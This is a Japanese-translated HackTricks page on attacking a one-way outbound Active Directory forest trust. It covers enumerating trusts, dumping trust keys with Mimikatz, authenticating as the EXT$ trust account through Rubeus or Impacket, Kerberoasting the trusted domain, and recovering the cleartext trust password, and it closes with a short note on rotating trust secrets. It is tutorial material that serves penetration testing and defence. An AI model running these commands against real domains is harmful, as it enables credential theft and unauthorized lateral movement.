# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>外部フォレストドメイン - 一方向（アウトバウンド）

{{#include ../../banners/hacktricks-training.md}}

このシナリオでは、**自分のドメイン**が別の**ドメイン／フォレスト**のプリンシパルに対して、いくつかの**権限**を**信頼**しています。

## <span class="translation-source-anchor" id="enumeration"></span>列挙

### <span class="translation-source-anchor" id="outbound-trust"></span>送信方向の信頼

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

AD モジュールを利用できる場合は、**信頼されたドメインオブジェクト（TDO）** も直接調べてください。これにより、後で容易な侵入経路が**FSP／グループの悪用**なのか、**信頼アカウントの悪用**なのかを判断する際に必要となる、生の LDAP ベースの信頼データを取得できます。

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

また、`CN=ForeignSecurityPrincipals` の外部プリンシパルに実際にどこでアクセス権が付与されているかも列挙してください。よくある成果は次のとおりです。

- サーバー／DC上での**ローカル管理者**権限（現在のドメイン内）
- ユーザー／コンピューター／GPOに対するACLを持つ**カスタムドメイングループ**への所属
- **コンピューターオブジェクト**を変更する権限。信頼の設定によっては、後に[RBCD](resource-based-constrained-delegation.md)につながる可能性があります

## <span class="translation-source-anchor" id="trust-account-attack"></span>信頼アカウント攻撃

ドメイン／フォレスト **B** からドメイン／フォレスト **A** への一方向の信頼（**B trusts A**）を作成すると、**A** 内に **B** の**信頼アカウント**が作成されます。**A**の送信方向の信頼という観点では、これは有用です。後に（信頼する側である）**B**を侵害できれば、そこで信頼シークレットをダンプし、`B$`として認証して**A**に戻れるからです。<sup>[[1]](#references)</sup>

ここで理解しておくべき重要な点は、信頼アカウントのパスワードと Kerberos マテリアルを、**信頼する**ドメインのドメインコントローラーから次の方法で抽出できることです。<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

これは、**信頼される**ドメインに作成された信頼アカウントが有効なプリンシパルであり、そのドメイン内で通常のドメインユーザーと同等の基本権限を持つためです。多くの場合、それだけで LDAP の列挙やチケットの要求を始め、次の権限昇格経路を見つけるには十分です。<sup>[[1]](#references)</sup>

`ext.local`が**信頼する**ドメインで、`root.local`が**信頼される**ドメインである場合、`root.local`内に`EXT$`というユーザーアカウントが作成されます。`ext.local`から信頼キーをダンプすると、`root.local`に対して`root.local\EXT$`として使用できる認証情報が見つかります。<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

次に、抽出した**RC4**キーを使って、`root.local`内で`root.local\EXT$`として認証します。<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

その後、そのプリンシパルとして信頼されたドメインを列挙します。たとえば、`root.local`内の価値の高いSPNをKerberoastします。<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Linuxから

**RC4**の信頼アカウントキーを取得できた場合は、Impacketを使ってLinuxからも同じ方法を実行できます。

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

**RC4**が受け入れられない場合は、取得した**平文パスワード**（または派生した**AES**キー）を使い、その足掛かりから通常の[Over-Pass-the-Hash／Pass-the-Key](over-pass-the-hash-pass-the-key.md)および[Kerberoast](kerberoast.md)の手順を利用してください。

### <span class="translation-source-anchor" id="key-material-gotchas"></span>キー素材に関する注意点

**信頼キー**と**信頼アカウントの認証情報**を混同しないでください。<sup>[[1]](#references)</sup>

- 一方向の信頼では、両側に**TDO**が保存されますが、実際の **`EXT$`ユーザーアカウントは信頼されるドメインにのみ存在します**。
- 現在の信頼アカウントのパスワードは、TDOの信頼シークレット（`NewPassword`／現在の信頼キー）に反映されます。
- **RC4**信頼キーは、信頼アカウントとして`asktgt`に再利用するのに最も手軽なアーティファクトです。既定の設定では、信頼アカウントの`msDS-SupportedEncryptionTypes`が空であることが多いため、通常はこれが使用可能な暗号化方式です。
- **AES信頼キー**を考えている場合は、ソルトが異なるため、信頼アカウントのAESキーとは互換性がないことに注意してください。

したがって、このページの手法では、ダンプした**RC4**のデータか、復元した**平文**パスワードのどちらかを使ってください。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>平文の信頼パスワードの取得

前の手順では、**平文パスワード**（これも**mimikatzでダンプされています**）ではなく、信頼ハッシュを使用しました。<sup>[[1]](#references)</sup>

平文パスワードは、mimikatzの\[ CLEAR ]出力を16進数から変換し、ヌルバイト`\x00`を削除することで取得できます。<sup>[[1]](#references)</sup>

![信頼アカウント攻撃 - 平文の信頼パスワードの取得：mimikatzの（ CLEAR ）出力を16進数から変換し、ヌル…](<../../images/image (938).png>)

信頼関係を作成する際、ユーザーが信頼のパスワードを入力しなければならない場合があります。このデモでは、キーは元の信頼パスワードであるため、人が読める形式です。キーがローテーションされると（既定では30日ごと）、平文は通常、人が読める形式ではなくなりますが、技術的には引き続き使用できます。<sup>[[1]](#references)</sup>

平文パスワードは、信頼アカウントとして通常の認証を行うために使用できます。これは、信頼アカウントのKerberos秘密鍵を使ってTGTを要求する方法の代替となります。ここでは、`ext.local`から`root.local`に問い合わせて、`Domain Admins`のメンバーを調べます。<sup>[[1]](#references)</sup>

![信頼アカウント攻撃 - 平文の信頼パスワードの取得：平文パスワードは、信頼アカウントとして通常の認証を行うために使用できます。TGTを要求する方法の代替…](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>実用上の制約

> [!WARNING]
> 信頼アカウントは、プリンシパルとして扱いにくいものです。**RUNAS／コンソール／RDP**などの対話型ログオンは、ここで想定される方法ではなく、**NTLM**認証の試行は`STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`で失敗する場合があります。代わりに、**Kerberosネットワークログオン**（`asktgt`、LDAP、CIFS、Kerberoast）を計画してください。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>永続化／クリーンアップに関する注意

信頼する側のドメインが侵害されたと防御側が判断した場合は、`netdom trust ... /resetOneSide ...`を使って**両側**の信頼シークレットをローテーションする必要があります。オペレーターの観点から重要なのは、**手動でリセットすると古い信頼情報が即座に無効になる**一方、通常の信頼パスワードのローテーションでは、切り替え中に現在値と以前の値が保持されることです。<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ドメイン間のセキュリティ境界としてのSIDフィルターとは？（第7部）– 信頼アカウント攻撃 – 信頼する側から信頼される側へ](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [ADフォレストの復旧 – 信頼パスワードのリセット](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
